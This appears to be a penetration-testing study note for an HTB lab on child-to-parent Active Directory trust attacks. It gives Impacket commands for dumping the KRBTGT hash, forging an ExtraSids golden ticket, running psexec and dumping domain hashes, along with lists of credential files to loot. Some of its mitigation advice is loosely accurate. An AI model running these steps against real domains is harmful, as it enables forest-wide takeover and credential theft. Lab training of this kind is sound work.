---
tags:
  - cpts
  - penetration-testing
  - child-parent-trust-attacks

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Child → Parent Trust Attacks from Linux

> **🎯 Objective:** Perform ExtraSids attacks to escalate privileges in Active Directory forests using Impacket toolkit.

---

## 📋 Overview

**Child → Parent Trust Attacks from Linux** leverage the Impacket toolkit to perform SID History exploitation, enabling attackers to escalate from a compromised child domain to complete forest control. This approach provides cross-platform capability for AD attacks using Python-based tools.

### Key Concepts:
- **SID History**: Allows users in a child domain to retain SIDs from parent domains.
- **Golden Ticket**: Kerberos ticket granting access across the entire Active Directory forest.
- **Impacket Toolkit**: Python library for low-level network protocol implementation and penetration testing.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
impacket-secretsdump logistics.inlanefreight.local/htb-student_adm@172.16.5.240 -just-dc-user LOGISTICS/krbtgt
```

### Service-Specific Enumeration
```bash
impacket-lookupsid logistics.inlanefreight.local/htb-student_adm@172.16.5.240 | grep "Domain SID"
impacket-lookupsid logistics.inlanefreight.local/htb-student_adm@172.16.5.5 | grep -B12 "Enterprise Admins"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Child domain compromise | Full access to child domain resources | High |
| SID History enabled in AD forest | Potential for cross-domain privilege escalation | Critical |
| Weak KRBTGT account security | Easy extraction of Kerberos ticket-granting credentials | Critical |

### Misconfiguration Checklist
- [ ] SID History is enabled in the Active Directory forest.
- [ ] KRBTGT account has weak or default password.
- [ ] Child domain trusts parent domain without proper restrictions.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Golden Ticket Creation with ExtraSids
```bash
impacket-ticketer -nthash 9d765b482771505cbe97411065964d5f -domain LOGISTICS.INLANEFREIGHT.LOCAL -domain-sid S-1-5-21-2806153819-209893948-922872689 -extra-sid S-1-5-21-3842939050-3880317879-2865463114-519 hacker
```

### Attack Vector 2: Automated ExtraSids Attack with raiseChild.py
```bash
impacket-raiseChild -target-exec 172.16.5.5 LOGISTICS.INLANEFREIGHT.LOCAL/htb-student_adm
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
export KRB5CCNAME=hacker.ccache
impacket-psexec LOGISTICS.INLANEFREIGHT.LOCAL/hacker@academy-ea-dc01.inlanefreight.local -k -no-pass -target-ip 172.16.5.5
```

### Persistence & Lateral Movement
```bash
secretsdump.py inlanefreight.local/administrator@172.16.5.5 -hashes aad3b435b51404eeaad3b435b51404ee:88ad09182de639ccc6579eb0849751cf -just-dc | grep bross
```

---

## 🗺️ Exam Mental Model

```text
Child Domain Compromise -> KRBTGT Hash Extraction -> Child SID Discovery -> Enterprise Admins SID Enumeration -> Golden Ticket Creation with ExtraSids -> Authenticate to Parent Domain -> Privilege Escalation -> Persistence & Lateral Movement
```

> [!SUCCESS] Cross-Platform Attack Rule of Thumb
> Use Impacket toolkit for cross-platform Active Directory attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Child domain compromise | Monitor child domain logs for unauthorized access attempts | Harden KRBTGT account security, restrict trust relationships |
| SID History enabled in AD forest | Regularly audit and disable SID History if not needed | Implement strict RBAC policies, monitor for unusual SIDs |
| Weak KRBTGT account security | Use strong passwords and enable Kerberos ticket logging | Enable Kerberos pre-authentication, enforce password complexity |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SID History allows users to retain SIDs from parent domains.
> 2. Golden Tickets provide full access across the AD forest.
> 3. Impacket toolkit is essential for cross-platform attacks.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberos Attacks]]
- [[Impacket Toolkit]]

---

## 🧪 Practice

- [ ] HTB Room: Child → Parent Trust
- [ ] CTF Challenge: AD Forest Compromise
- [ ] Reproduce exploit manually without tools